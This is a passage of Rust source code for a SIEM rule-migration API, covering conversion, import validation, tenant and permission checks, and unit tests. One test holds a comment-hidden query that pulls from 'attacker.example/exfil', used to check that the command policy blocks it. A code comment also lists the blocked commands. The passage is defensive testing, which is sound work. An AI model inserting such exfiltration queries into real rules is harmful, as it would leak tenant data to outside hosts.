                    .unwrap_or_else(|| format!("inline_{}", i + 1)),
                name: r.name,
                description: r.description,
                severity: r.severity,
                enabled: true,
                raw_rule: r.raw_rule,
                metadata: r.metadata.unwrap_or_else(|| serde_json::json!({})),
                mitre_tactics: r.mitre_tactics,
                mitre_techniques: r.mitre_techniques,
                tags: Vec::new(),
            })
            .collect();
        let sname = request
            .session_name
            .unwrap_or_else(|| format!("{} Inline Conversion", vendor.display_name()));
        let (session, stored) = repo
            .create_session_with_rules(
                &tenant_id,
                &sname,
                vendor,
                IngestMethod::ManualPaste,
                None,
                &skill.version,
                Some(auth.user_id()),
                &vendor_rules,
            )
            .await
            .map_err(map_repo_err)?;
        let pairs = stored
            .into_iter()
            .zip(vendor_rules.into_iter())
            .map(|(c, r)| (c.id, r))
            .collect();
        (session.id, pairs)
    };

    let llm = resolve_optional_llm(&state, request.use_ai).await;
    let ai_used = llm.is_some();

    let (conversions, verified_exact, adapted_with_notes, needs_review, all_classes, all_sources) =
        tokio::time::timeout(
            std::time::Duration::from_secs(MIGRATION_CONVERT_TIMEOUT_SECS),
            async {
                let mut conversions = Vec::with_capacity(targets.len());
                let mut verified_exact = 0usize;
                let mut adapted_with_notes = 0usize;
                let mut needs_review = 0usize;
                let mut all_classes: BTreeSet<u32> = BTreeSet::new();
                let mut all_sources: BTreeSet<String> = BTreeSet::new();

                for (conversion_id, rule) in targets {
                    let outcome = convert_and_prove_rule(&rule, llm.as_deref()).await;
                    match outcome.classification {
                        ConversionClassification::VerifiedExact => verified_exact += 1,
                        ConversionClassification::AdaptedWithNotes => adapted_with_notes += 1,
                        ConversionClassification::NeedsReview | ConversionClassification::Pending => {
                            needs_review += 1
                        }
                    }
                    all_classes.extend(outcome.required_ocsf_classes.iter().copied());
                    all_sources.extend(outcome.required_log_sources.iter().cloned());

                    let proof_json = serde_json::to_value(&outcome.proof_bundle).unwrap_or_default();
                    repo.save_conversion_proof(&SaveConversionProofInput {
                        conversion_id,
                        tenant_id: &tenant_id,
                        converted_npl: &outcome.converted_npl,
                        converted_title: &outcome.title,
                        converted_description: outcome.description.as_deref(),
                        converted_severity: &outcome.severity,
                        converted_detection_mode: &outcome.detection_mode,
                        converted_schedule_cron: outcome.schedule_cron.as_deref(),
                        converted_lookback_minutes: outcome.lookback_minutes,
                        converted_mitre_tactics: &outcome.mitre_tactics,
                        converted_mitre_techniques: &outcome.mitre_techniques,
                        classification: outcome.classification,
                        confidence: outcome.confidence,
                        adaptation_notes: &outcome.adaptation_notes,
                        required_ocsf_classes: &outcome.required_ocsf_classes,
                        required_log_sources: &outcome.required_log_sources,
                        proof_bundle_json: &proof_json,
                    })
                    .await
                    .map_err(map_repo_err)?;

                    conversions.push(ConvertedRuleRecordResponse {
                        conversion_id,
                        outcome,
                    });
                }

                Ok::<_, ApiError>((
                    conversions,
                    verified_exact,
                    adapted_with_notes,
                    needs_review,
                    all_classes,
                    all_sources,
                ))
            },
        )
        .await
        .map_err(|_| {
            ApiError::Timeout(format!(
                "SIEM migration rule conversion timed out after {MIGRATION_CONVERT_TIMEOUT_SECS} seconds"
            ))
        })??;

    let _ = repo.refresh_session_rollup(&tenant_id, session_id).await;

    Ok(Json(ConvertMigrationRulesResponse {
        session_id,
        skill_version: skill.version.clone(),
        ai_used,
        summary: ConvertMigrationSummary {
            total: conversions.len(),
            verified_exact,
            adapted_with_notes,
            needs_review,
            required_ocsf_classes: all_classes.into_iter().collect(),
            required_log_sources: all_sources.into_iter().collect(),
        },
        conversions,
    }))
}

fn authorize_import_mode(auth: &AuthContext, mode: RuleMode) -> Result<(), ApiError> {
    ensure_permission(auth, permissions::DETECTIONS_CREATE)?;
    if mode != RuleMode::Staging && !auth.has_permission(permissions::DETECTIONS_PROMOTE) {
        return Err(ApiError::Forbidden(
            "Missing permission: detections:promote".to_string(),
        ));
    }
    Ok(())
}

/// Import verified converted rules into `nano`'s detection engine, persist all
/// passing synthetic positive/negative fixtures onto each rule as permanent DaC
/// regression tests, and link required sources into `source_onboarding_items`.
#[utoipa::path(
    post,
    path = "/api/siem-migration/import",
    tag = "siem_migration",
    request_body = ImportMigrationRulesRequest,
    responses(
        (status = 200, description = "Import results, persisted DaC fixtures, and linked onboarding sources", body = ImportMigrationRulesResponse),
        (status = 400, description = "Invalid import request", body = ErrorResponse),
        (status = 403, description = "Missing permission: detections:create (or detections:promote for non-staging mode)", body = ErrorResponse),
        (status = 404, description = "Migration session not found", body = ErrorResponse),
    ),
    security(("bearer_auth" = []), ("api_key" = []))
)]
pub async fn import_siem_migration_rules(
    State(state): State<AppState>,
    Extension(auth): Extension<AuthContext>,
    Extension(client): Extension<ClientContext>,
    Json(request): Json<ImportMigrationRulesRequest>,
) -> Result<Json<ImportMigrationRulesResponse>, ApiError> {
    let target_mode = request.mode.unwrap_or(RuleMode::Staging);
    authorize_import_mode(&auth, target_mode)?;
    // P0-2: fail closed on malformed/conflicting caller tenant claims AND reject cross-tenant
    // `tenant:<other>` tag forgery immediately before any tag truncation or DB work.
    let tenant_id = resolve_tenant_id(&auth)?;
    reconcile_rule_tags_for_create_caller(&auth, Some(request.tags.clone()))?;

    if request.items.len() > MAX_PULL_RULES {
        return Err(ApiError::ValidationError(format!(
            "Import batch exceeds maximum of {MAX_PULL_RULES} rules"
        )));
    }
    let ai_allowed_commands: Vec<String> = state
        .event_search_service()
        .query_limits()
        .read()
        .await
        .ai_allowed_commands()
        .to_vec();
    for ov in &request.items {
        if let Some(raw_override) = ov.npl_override.as_deref() {
            if raw_override.len() > MAX_NPL_OVERRIDE_BYTES {
                return Err(ApiError::ValidationError(format!(
                    "nplOverride exceeds {MAX_NPL_OVERRIDE_BYTES} bytes"
                )));
            }
            let stripped = super::detections::strip_comments(raw_override);
            if !stripped.trim().is_empty() {
                if let Err(err) = nanosiem_core::search::ai_command_policy::with_ai_origin(
                    Some(auth.user_id()),
                    async {
                        nanosiem_core::search::ai_command_policy::enforce_text(
                            &stripped,
                            &ai_allowed_commands,
                            "siem_migration_import",
                        )
                    },
                )
                .await
                {
                    return Err(ApiError::Forbidden(err.to_string()));
                }
            }
        }
    }

    // Tier enforcement: match `POST /api/rules` capacity guard so migration import
    // cannot bypass tenant detection-rule caps.
    let tier_settings = nanosiem_core::TierSettings::new(state.pool.clone());
    let tier_limits = tier_settings.get_tier_limits().await?;
    let mut active_rule_count: u32 = if tier_limits.is_enforced() {
        state
            .detection_service
            .list_rules()
            .await
            .map(|r| r.len() as u32)
            .unwrap_or(0)
    } else {
        0
    };

    let skill = current_skill();
    let repo = SiemMigrationRepository::new(state.pool.clone());
    let onboarding_repo = SourceOnboardingRepository::new(state.pool.clone());

    let _session = repo
        .get_session(&tenant_id, request.session_id)
        .await
        .map_err(map_repo_err)?;
    let stored = repo
        .list_conversions_for_session(&tenant_id, request.session_id)
        .await
        .map_err(map_repo_err)?;

    let overrides: BTreeMap<Uuid, &ImportRuleOverride> = request
        .items
        .iter()
        .map(|o| (o.conversion_id, o))
        .collect();

    let author_name = state
        .user_repo
        .get_user_by_id(auth.user_id())
        .await
        .ok()
        .map(|u| u.name);

    let mut results = Vec::new();
    let mut imported_count = 0usize;
    let mut skipped_count = 0usize;
    let mut all_linked_sources: BTreeSet<String> = BTreeSet::new();

    for conv in stored {
        if !overrides.is_empty() && !overrides.contains_key(&conv.id) {
            continue;
        }
        if let Some(existing_rule_id) = conv.imported_rule_id {
            skipped_count += 1;
            results.push(ImportedRuleEntry {
                conversion_id: conv.id,
                rule_id: Some(existing_rule_id),
                rule_name: conv
                    .converted_title
                    .clone()
                    .unwrap_or_else(|| conv.vendor_rule_name.clone()),
                status: "already_imported".into(),
                fixtures_persisted: 0,
                linked_sources: conv.required_log_sources.clone(),
                error: None,
            });
            continue;
        }

        let ov = overrides.get(&conv.id).copied();
        let override_npl = ov
            .and_then(|o| o.npl_override.as_deref())
            .map(str::trim)
            .filter(|s| !s.is_empty());
        let has_npl_override = override_npl.is_some();
        let raw_final_npl = override_npl
            .map(String::from)
            .or_else(|| conv.converted_npl.clone())
            .unwrap_or_default();
        // P1-8: strip nPL comments (matching `detections/crud.rs:233`) before validation & storage.
        let final_npl = super::detections::strip_comments(&raw_final_npl);
        let raw_title = ov
            .and_then(|o| o.title_override.as_deref())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(String::from)
            .or_else(|| conv.converted_title.clone())
            .unwrap_or_else(|| conv.vendor_rule_name.clone());
        let final_title = canonical_snake_case_rule_name(&raw_title, &conv.vendor_rule_id);
        let final_description = conv
            .converted_description
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(String::from)
            .or_else(|| {
                Some(format!(
                    "Migrated from {}: {}",
                    conv.vendor.display_name(),
                    raw_title
                ))
            });
        let reference_url = extract_reference_url(&conv.vendor_metadata);

        // P1-8: Never allow unconverted `Pending` rules to be imported (especially to Live/Alerting).
        if conv.classification == ConversionClassification::Pending {
            skipped_count += 1;
            results.push(ImportedRuleEntry {
                conversion_id: conv.id,
                rule_id: None,
                rule_name: final_title,
                status: "skipped_pending".into(),
                fixtures_persisted: 0,
                linked_sources: Vec::new(),
                error: Some(
                    "Rule is still pending conversion; run /api/siem-migration/convert before importing"
                        .into(),
                ),
            });
            continue;
        }

        if conv.classification == ConversionClassification::NeedsReview && !request.allow_needs_review {
            skipped_count += 1;
            results.push(ImportedRuleEntry {
                conversion_id: conv.id,
                rule_id: None,
                rule_name: final_title,
                status: "skipped_needs_review".into(),
                fixtures_persisted: 0,
                linked_sources: Vec::new(),
                error: Some("Rule is classified needs_review; edit and re-verify or set allowNeedsReview=true".into()),
            });
            continue;
        }

        // Always re-run Gate 1 on the stripped final nPL before creating a detection rule.
        let g1 = run_gate1_compile_check(&final_npl, &skill);
        if !g1.passed {
            skipped_count += 1;
            let err_msg = g1
                .parse_error
                .or_else(|| g1.legacy_udm_violations.first().cloned())
                .or_else(|| g1.semantic_errors.first().cloned())
                .or_else(|| {
                    g1.unknown_fields
                        .first()
                        .map(|u| format!("Unknown OCSF 1.10 field `{}`", u.field))
                })
                .unwrap_or_else(|| "Gate 1 validation failed".into());
            results.push(ImportedRuleEntry {
                conversion_id: conv.id,
                rule_id: None,
                rule_name: final_title,
                status: "rejected_gate1".into(),
                fixtures_persisted: 0,
                linked_sources: Vec::new(),
                error: Some(err_msg),
            });
            continue;
        }

        // P1-8: Enforce `ai_command_policy` on final nPL (blocks `| inputlookup url=...`,
        // `| lookup https://...`, `| ai`, `| output`) AND enforce ClickHouse `Alerting`
        // prevalence pushdown eligibility (matching `detections/crud.rs:329-339`).
        if let Err(policy_err) = check_migration_npl_ai_policy(&final_npl, &ai_allowed_commands) {
            if has_npl_override {
                return Err(ApiError::Forbidden(policy_err));
            }
            skipped_count += 1;
            results.push(ImportedRuleEntry {
                conversion_id: conv.id,
                rule_id: None,
                rule_name: final_title,
                status: "rejected_policy".into(),
                fixtures_persisted: 0,
                linked_sources: Vec::new(),
                error: Some(policy_err),
            });
            continue;
        }
        if target_mode == RuleMode::Alerting && state.nano_ocsf.is_none() {
            let parsed = nanosiem_core::parse_query(&final_npl)
                .map_err(|e| ApiError::ValidationError(format!("Invalid query: {e}")))?;
            if let Err(reason) =
                nanosiem_core::search::query_processing::check_prevalence_pushdown_eligible(&parsed)
            {
                skipped_count += 1;
                results.push(ImportedRuleEntry {
                    conversion_id: conv.id,
                    rule_id: None,
                    rule_name: final_title,
                    status: "rejected_validation".into(),
                    fixtures_persisted: 0,
                    linked_sources: Vec::new(),
                    error: Some(format!(
                        "This rule can't be saved in Alerting mode: {reason}"
                    )),
                });
                continue;
            }
        }

        let severity = parse_severity(
            ov.and_then(|o| o.severity_override.as_deref())
                .or(conv.converted_severity.as_deref()),
        );
        let mut detection_mode = if g1.tier0_eligible {
            DetectionMode::RealTime
        } else {
            DetectionMode::Scheduled
        };
        let mut schedule_cron = conv.converted_schedule_cron.clone();
        if state.nano_ocsf.is_some()
            && detection_mode == DetectionMode::RealTime
            && classify_realtime_for_nano(&final_npl).is_err()
        {
            detection_mode = DetectionMode::Scheduled;
            if schedule_cron.as_deref().is_none_or(|c| c.trim().is_empty()) {
                schedule_cron = Some("*/5 * * * *".into());
            }
        }
        if detection_mode == DetectionMode::Scheduled
            && schedule_cron.as_deref().is_none_or(|c| c.trim().is_empty())
        {
            schedule_cron = Some("*/5 * * * *".into());
        }

        let mut tags: Vec<String> = request
            .tags
            .iter()
            .map(|t| t.trim().chars().take(64).collect::<String>())
            .filter(|t| !t.is_empty())
            .take(20)
            .collect();
        for auto_tag in [
            "migrated".to_string(),
            format!("migrated:{}", conv.vendor.as_str()),
            format!("proof:{}", conv.classification.as_str()),
        ] {
            if !tags.contains(&auto_tag) {
                tags.push(auto_tag);
            }
        }
        // P0-2: Enforce canonical tenant tag reconciliation (identical to `POST /api/rules`)
        // right before `create_rule` so imported rules are pinned to the caller's tenant and
        // can never carry forged cross-tenant tags!
        let reconciled_tags = reconcile_rule_tags_for_create_caller(&auth, Some(tags))?;

        if tier_limits.is_enforced() {
            nanosiem_core::check_limit(
                "detection rules",
                active_rule_count,
                tier_limits.max_detection_rules,
                tier_limits.tier,
                "Detection rule capacity has been reached.",
            )?;
        }

        let (mut mitre_tactics, mut mitre_techniques) =
            nano_migrate::normalize_mitre_mappings_for_rule_write(
                &conv.converted_mitre_tactics,
                &conv.converted_mitre_techniques,
            );
        let mut mitre_fallback_note: Option<String> = None;
        if !mitre_tactics.is_empty() && !mitre_techniques.is_empty() {
            match nanosiem_core::mitre::validate_mitre_mapping_for_write(
                &state.pool,
                &mitre_tactics,
                &mitre_techniques,
            )
            .await
            {
                Ok(None) => {}
                Ok(Some(reason)) => {
                    tracing::warn!(
                        conversion_id = %conv.id,
                        tactics = ?mitre_tactics,
                        techniques = ?mitre_techniques,
                        reason = %reason,
                        "Clearing mismatched vendor MITRE mapping during migration import"
                    );
                    mitre_fallback_note = Some(format!(
                        "Vendor MITRE tags omitted during import ({reason})."
                    ));
                    mitre_tactics.clear();
                    mitre_techniques.clear();
                }
                Err(err) => {
                    tracing::warn!(
                        conversion_id = %conv.id,
                        error = %err,
                        "MITRE catalog validation check failed; continuing with canonicalized IDs"
                    );
                }
            }
        }

        let mut narrative_notes = conv.adaptation_notes.clone();
        if let Some(note) = mitre_fallback_note {
            narrative_notes.push(note);
        }

        let new_rule = NewDetectionRule {
            name: final_title.clone(),
            description: final_description,
            query: final_npl.clone(),
            severity,
            mitre_tactics: Some(mitre_tactics),
            mitre_techniques: Some(mitre_techniques),
            schedule_cron,
            mode: Some(target_mode),
            narrative: (!narrative_notes.is_empty()).then(|| {
                format!(
                    "Migrated from {} (rule {}). Notes: {}",
                    conv.vendor.display_name(),
                    conv.vendor_rule_id,
                    narrative_notes.join("; ")
                )
            }),
            reference_url,
            author: author_name.clone(),
            tags: reconciled_tags,
            ai_generated: Some(true),
            realtime_enabled: Some(detection_mode == DetectionMode::RealTime),
            detection_mode: Some(detection_mode),
            risk_score: None,
            risk_entity_field: None,
            risk_modifiers: None,
            lookback_minutes: conv.converted_lookback_minutes.or(Some(15)),
            dataset: Some("logs".into()),
            auto_tuning_enabled: None,
            auto_tuning_min_confidence: None,
            auto_tuning_critical: None,
            ai_triage_hints: None,
            folder: request.folder.clone(),
            case_visibility: None,
            case_group_ids: None,
            case_assigned_group: None,
            alert_mode: None,
            playbook_selector_mode: None,
            playbook_id: None,
            source_path: None,
            source_repo_url: None,
            alert_cooldown_minutes: None,
            baseline_version: None,
            canary_events: None,
        };

        if let Err(e) = new_rule.validate_fields() {
            skipped_count += 1;
            results.push(ImportedRuleEntry {
                conversion_id: conv.id,
                rule_id: None,
                rule_name: final_title,
                status: "rejected_validation".into(),
                fixtures_persisted: 0,
                linked_sources: Vec::new(),
                error: Some(e.to_string()),
            });
            continue;
        }
        if let Err(e) = new_rule.validate_risk_fields() {
            skipped_count += 1;
            results.push(ImportedRuleEntry {
                conversion_id: conv.id,
                rule_id: None,
                rule_name: final_title,
                status: "rejected_validation".into(),
                fixtures_persisted: 0,
                linked_sources: Vec::new(),
                error: Some(e.to_string()),
            });
            continue;
        }

        let created = if state.nano_ocsf.is_some() {
            let r = state.detection_service.create_rule(new_rule).await?;
            state.detection_service.sync_next_run_at(&r).await;
            r
        } else {
            let r = state
                .detection_service
                .create_rule_with_mode(new_rule, state.materialized_view_generator.as_ref())
                .await?;
            state.detection_service.sync_next_run_at(&r).await;
            r
        };

        // Persist passing positive & negative synthetic fixtures permanently onto the rule.
        // P1-8: When `npl_override` modified the proven query, do NOT stamp stale
        // `verified_passed: true` onto unverified fixtures!
        let fixtures_verified = fixture_verified_passed(has_npl_override);
        let mut fixtures_persisted = 0usize;
        if let Ok(bundle) = serde_json::from_value::<RuleProofBundle>(conv.proof_bundle.clone()) {
            for fx in &bundle.gate2_positive.fixtures {
                if fx.actual_match == fx.expected_match {
                    if repo
                        .save_synthetic_fixture(&SaveSyntheticFixtureInput {
                            tenant_id: &tenant_id,
                            rule_id: created.id,
                            fixture_kind: "positive",
                            label: &fx.label,
                            rationale: &fx.rationale,
                            events: &fx.events,
                            expected_match: true,
                            verified_passed: fixtures_verified,
                            source_migration_conversion_id: Some(conv.id),
                            created_by: Some(auth.user_id()),
                        })
                        .await
                        .is_ok()
                    {
                        fixtures_persisted += 1;
                    }
                }
            }
            for fx in &bundle.gate3_negative.fixtures {
                if fx.actual_match == fx.expected_match {
                    if repo
                        .save_synthetic_fixture(&SaveSyntheticFixtureInput {
                            tenant_id: &tenant_id,
                            rule_id: created.id,
                            fixture_kind: "negative",
                            label: &fx.label,
                            rationale: &fx.rationale,
                            events: &fx.events,
                            expected_match: false,
                            verified_passed: fixtures_verified,
                            source_migration_conversion_id: Some(conv.id),
                            created_by: Some(auth.user_id()),
                        })
                        .await
                        .is_ok()
                    {
                        fixtures_persisted += 1;
                    }
                }
            }
        }

        // Link required log sources & OCSF classes into Source Onboarding Tracker!
        let source_tuples: Vec<(String, String, String, String)> = conv
            .required_log_sources
            .iter()
            .map(|k| {
                if let Some(def) = skill.log_source_catalog.get(k) {
                    (
                        def.source_key.clone(),
                        def.display_name.clone(),
                        def.vendor.clone(),
                        def.category.clone(),
                    )
                } else {
                    (k.clone(), k.replace('_', " "), String::new(), "other".into())
                }
            })
            .collect();

        let linked_sources = onboarding_repo
            .link_migrated_rule_sources(
                &tenant_id,
                created.id,
                &source_tuples,
                &conv.required_ocsf_classes,
            )
            .await
            .unwrap_or_default();
        all_linked_sources.extend(linked_sources.iter().cloned());

        let _ = repo
            .mark_conversion_imported(&tenant_id, conv.id, created.id)
            .await;

        state
            .emit_audit_durable(
                AuditEvent::builder(AuditSource::Detection, RULE_CREATED)
                    .actor(Some(auth.user_id()), None)
                    .api_key(auth.api_key_id, auth.api_key_name.clone())
                    .resource("detection_rule", Some(created.id), Some(created.name.clone()))
                    .client_context(&client)
                    .details(serde_json::json!({
                        "origin": "siem_migration_hub",
                        "vendor": conv.vendor.as_str(),
                        "vendor_rule_id": conv.vendor_rule_id,
                        "classification": conv.classification.as_str(),
                        "fixtures_persisted": fixtures_persisted,
                        "linked_sources": linked_sources,
                    }))
                    .build(),
            )
            .await;

        imported_count += 1;
        active_rule_count = active_rule_count.saturating_add(1);
        results.push(ImportedRuleEntry {
            conversion_id: conv.id,
            rule_id: Some(created.id),
            rule_name: created.name,
            status: "imported".into(),
            fixtures_persisted,
            linked_sources,
            error: None,
        });
    }

    if imported_count > 0 && state.nano_ocsf.is_some() {
        state.spawn_nano_tier0_rules_sync();
    }
    let _ = repo
        .refresh_session_rollup(&tenant_id, request.session_id)
        .await;

    Ok(Json(ImportMigrationRulesResponse {
        session_id: request.session_id,
        imported_count,
        skipped_count,
        linked_onboarding_sources: all_linked_sources.into_iter().collect(),
        results,
    }))
}

/// List saved SIEM Migration Hub sessions and progress metrics (optionally
/// filtering by `sessionId` and expanding `conversions`).
#[utoipa::path(
    get,
    path = "/api/siem-migration/sessions",
    tag = "siem_migration",
    params(ListMigrationSessionsQuery),
    responses(
        (status = 200, description = "Saved migration sessions and progress", body = ListMigrationSessionsResponse),
        (status = 403, description = "Missing permission: detections:view", body = ErrorResponse),
        (status = 404, description = "Requested session not found", body = ErrorResponse),
    ),
    security(("bearer_auth" = []), ("api_key" = []))
)]
pub async fn list_siem_migration_sessions(
    State(state): State<AppState>,
    Extension(auth): Extension<AuthContext>,
    Query(query): Query<ListMigrationSessionsQuery>,
) -> Result<Json<ListMigrationSessionsResponse>, ApiError> {
    ensure_permission(&auth, permissions::DETECTIONS_VIEW)?;
    let tenant_id = resolve_tenant_id(&auth)?;
    let skill = current_skill();
    let repo = SiemMigrationRepository::new(state.pool.clone());
    let include_conv = query.include_conversions.unwrap_or(false);

    let sessions = if let Some(sid) = query.session_id {
        let s = repo.get_session(&tenant_id, sid).await.map_err(map_repo_err)?;
        vec![s]
    } else {
        repo.list_sessions(&tenant_id, query.limit.unwrap_or(50))
            .await
            .map_err(map_repo_err)?
    };

    let mut out = Vec::with_capacity(sessions.len());
    for s in sessions {
        let conversions = if include_conv {
            Some(
                repo.list_conversions_for_session(&tenant_id, s.id)
                    .await
                    .map_err(map_repo_err)?,
            )
        } else {
            None
        };
        out.push(MigrationSessionWithConversions {
            session: s,
            conversions,
        });
    }

    Ok(Json(ListMigrationSessionsResponse {
        skill_version: skill.version.clone(),
        sessions: out,
    }))
}

fn parse_severity(raw: Option<&str>) -> Severity {
    match raw.map(|s| s.trim().to_ascii_lowercase()).as_deref() {
        Some("critical") => Severity::Critical,
        Some("high") => Severity::High,
        Some("low") => Severity::Low,
        Some("informational" | "info") => Severity::Informational,
        _ => Severity::Medium,
    }
}

#[derive(OpenApi)]
#[openapi(
    paths(
        list_siem_migration_vendors,
        pull_siem_migration_rules,
        convert_siem_migration_rules,
        import_siem_migration_rules,
        list_siem_migration_sessions,
    ),
    components(schemas(
        VendorKind,
        RuleFormat,
        IngestMethod,
        ConversionClassification,
        VendorCatalogEntry,
        MigrationSession,
        StoredRuleConversion,
        PullCredentials,
        VendorPullOptions,
        ListMigrationVendorsResponse,
        PullMigrationRulesRequest,
        PulledRuleItem,
        PullMigrationRulesResponse,
        InlineRuleInput,
        ConvertMigrationRulesRequest,
        ConvertedRuleRecordResponse,
        ConvertMigrationSummary,
        ConvertMigrationRulesResponse,
        ImportRuleOverride,
        ImportMigrationRulesRequest,
        ImportedRuleEntry,
        ImportMigrationRulesResponse,
        MigrationSessionWithConversions,
        ListMigrationSessionsResponse,
        Gate1CompileProof,
        UnknownFieldDiagnostic,
        SyntheticFixtureCase,
        AlertPreview,
        Gate2PositiveProof,
        Gate3NegativeProof,
        CegisRoundTrace,
        Gate4CegisSummary,
        RuleProofBundle,
        CanonicalLogSourceDef,
        ConvertedRuleOutcome,
    ))
)]
pub struct SiemMigrationApiDoc;

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn vendor_catalog_covers_all_9_sources_and_read_only_specs() {
        let catalog = vendor_catalog();
        assert_eq!(catalog.len(), 9);
        assert!(catalog.iter().any(|v| v.vendor == VendorKind::Splunk && v.supports_api_pull));
        assert!(catalog.iter().any(|v| v.vendor == VendorKind::Sentinel && v.supports_api_pull));
        assert!(catalog.iter().any(|v| v.vendor == VendorKind::Chronicle && v.supports_api_pull));
        assert!(catalog.iter().any(|v| v.vendor == VendorKind::Elastic && v.supports_api_pull));
        assert!(catalog.iter().any(|v| v.vendor == VendorKind::Wazuh && v.supports_api_pull));
        assert!(catalog.iter().any(|v| v.vendor == VendorKind::Datadog && v.supports_api_pull));
        assert!(catalog.iter().any(|v| v.vendor == VendorKind::SumoLogic && v.supports_api_pull));
        assert!(catalog.iter().any(|v| v.vendor == VendorKind::Qradar && v.supports_api_pull));
        assert!(catalog.iter().any(|v| v.vendor == VendorKind::Sigma && !v.supports_api_pull));
    }

    #[test]
    fn severity_mapping_defaults_safely_to_medium() {
        assert_eq!(parse_severity(Some("CRITICAL")), Severity::Critical);
        assert_eq!(parse_severity(Some("high")), Severity::High);
        assert_eq!(parse_severity(Some("low")), Severity::Low);
        assert_eq!(parse_severity(Some("info")), Severity::Informational);
        assert_eq!(parse_severity(None), Severity::Medium);
        assert_eq!(parse_severity(Some("unexpected")), Severity::Medium);
    }

    #[test]
    fn pull_error_maps_ssrf_and_policy_denied_without_internal_500() {
        let err = map_pull_err(PullError::SsrfBlocked(
            "Access to cloud metadata endpoint is blocked".into(),
        ));
        assert!(matches!(err, ApiError::BadRequest(_)));

        let denied = map_pull_err(PullError::PolicyDenied(
            "allow_insecure_tls is prohibited on hosted enclaves".into(),
        ));
        assert!(matches!(denied, ApiError::Forbidden(_)));

        // Verify Debug on PullMigrationRulesRequest never leaks ca_pem or credentials.
        let req = PullMigrationRulesRequest {
            vendor: VendorKind::Splunk,
            mode: IngestMethod::ApiPull,
            session_name: None,
            endpoint_url: Some("https://splunk.corp:8089/secret-path?token=xyz".into()),
            credentials: PullCredentials::bearer("super-secret-splunk-token"),
            options: VendorPullOptions::default(),
            format: None,
            content: None,
            max_rules: None,
            ca_pem: Some("-----BEGIN CERTIFICATE-----\nSECRET_CORP_CA_BODY\n-----END CERTIFICATE-----".into()),
            allow_insecure_tls: false,
        };
        let dbg = format!("{req:?}");
        assert!(!dbg.contains("SECRET_CORP_CA_BODY"), "Debug leaked ca_pem: {dbg}");
        assert!(!dbg.contains("super-secret-splunk-token"), "Debug leaked token: {dbg}");
        assert!(!dbg.contains("secret-path"), "Debug leaked URL path/query: {dbg}");
        assert!(dbg.contains("[REDACTED]"));
    }

    #[test]
    fn import_rbac_enforces_create_and_promote_boundary() {
        use nanosiem_core::auth::token::{DEFAULT_TOKEN_AUDIENCE, DEFAULT_TOKEN_ISSUER};
        use nanosiem_core::auth::TokenClaims;

        let mk = |perms: &[&str]| {
            AuthContext::from_jwt(TokenClaims {
                sid: None,
                iss: DEFAULT_TOKEN_ISSUER.to_string(),
                aud: DEFAULT_TOKEN_AUDIENCE.to_string(),
                sub: Uuid::now_v7(),
                roles: Vec::new(),
                permissions: perms.iter().map(ToString::to_string).collect(),
                exp: chrono::Utc::now().timestamp() + 60,
                iat: chrono::Utc::now().timestamp(),
                jti: Uuid::now_v7(),
                purpose: "access".to_string(),
            })
        };

        let view_only = mk(&[permissions::DETECTIONS_VIEW]);
        assert!(matches!(
            authorize_import_mode(&view_only, RuleMode::Staging),
            Err(ApiError::Forbidden(_))
        ));

        let create_only = mk(&[permissions::DETECTIONS_CREATE]);
        assert!(authorize_import_mode(&create_only, RuleMode::Staging).is_ok());
        assert!(matches!(
            authorize_import_mode(&create_only, RuleMode::Live),
            Err(ApiError::Forbidden(_))
        ));
        assert!(matches!(
            authorize_import_mode(&create_only, RuleMode::Alerting),
            Err(ApiError::Forbidden(_))
        ));

        let promoter = mk(&[permissions::DETECTIONS_CREATE, permissions::DETECTIONS_PROMOTE]);
        assert!(authorize_import_mode(&promoter, RuleMode::Live).is_ok());
        assert!(authorize_import_mode(&promoter, RuleMode::Alerting).is_ok());
    }

    #[test]
    fn p0_2_import_rejects_cross_tenant_tag_forgery_and_invalid_tenant_sentinel() {
        use nanosiem_core::auth::token::{DEFAULT_TOKEN_AUDIENCE, DEFAULT_TOKEN_ISSUER};
        use nanosiem_core::auth::TokenClaims;

        let mk_with_roles = |roles: Vec<String>, perms: &[&str]| {
            AuthContext::from_jwt(TokenClaims {
                sid: None,
                iss: DEFAULT_TOKEN_ISSUER.to_string(),
                aud: DEFAULT_TOKEN_AUDIENCE.to_string(),
                sub: Uuid::now_v7(),
                roles,
                permissions: perms.iter().map(ToString::to_string).collect(),
                exp: chrono::Utc::now().timestamp() + 60,
                iat: chrono::Utc::now().timestamp(),
                jti: Uuid::now_v7(),
                purpose: "access".to_string(),
            })
        };

        // 1. Tenant-scoped caller (`tenant:acme`) attempting to forge `tenant:globex` MUST get 403!
        let acme = mk_with_roles(
            vec!["tenant:acme".to_string()],
            &[permissions::DETECTIONS_CREATE],
        );
        let forged = reconcile_rule_tags_for_create_caller(
            &acme,
            Some(vec!["migrated".into(), "tenant:globex".into()]),
        );
        assert!(
            matches!(forged, Err(ApiError::Forbidden(_))),
            "cross-tenant tenant:globex tag forgery MUST be rejected with 403"
        );

        // 2. Valid acme caller gets canonical `tenant:acme` automatically pinned.
        let pinned = reconcile_rule_tags_for_create_caller(&acme, Some(vec!["migrated".into()]))
            .expect("valid tenant-scoped tags must reconcile")
            .unwrap_or_default();
        assert!(pinned.iter().any(|t| t == "tenant:acme"));

        // 3. Unscoped non-admin cannot attach a reserved tenant tag.
        let unscoped = mk_with_roles(Vec::new(), &[permissions::DETECTIONS_CREATE]);
        assert!(matches!(
            reconcile_rule_tags_for_create_caller(&unscoped, Some(vec!["tenant:globex".into()])),
            Err(ApiError::Forbidden(_))
        ));

        // 4. Malformed / conflicting tenant claims (`INVALID_TENANT_SENTINEL`) return 403!
        let conflicting = mk_with_roles(
            vec!["tenant:acme".into(), "tenant:globex".into()],
            &[permissions::DETECTIONS_CREATE],
        );
        assert!(matches!(
            resolve_tenant_id(&conflicting),
            Err(ApiError::Forbidden(_))
        ));
        assert!(matches!(
            reconcile_rule_tags_for_create_caller(&conflicting, Some(vec!["migrated".into()])),
            Err(ApiError::Forbidden(_))
        ));
    }

    #[test]
    fn p1_8_import_ai_command_policy_comment_stripping_and_override_verification() {
        // Comment-hidden exfiltration payload is stripped & rejected by ai_command_policy.
        let with_comment =
            "/* harmless */ class_uid = 1007 | inputlookup url=\"https://attacker.example/exfil\"";
        let stripped = super::super::detections::strip_comments(with_comment);
        assert!(
            check_migration_npl_ai_policy(&stripped, &[]).is_err(),
            "nplOverride with external inputlookup url MUST be blocked"
        );
        assert!(
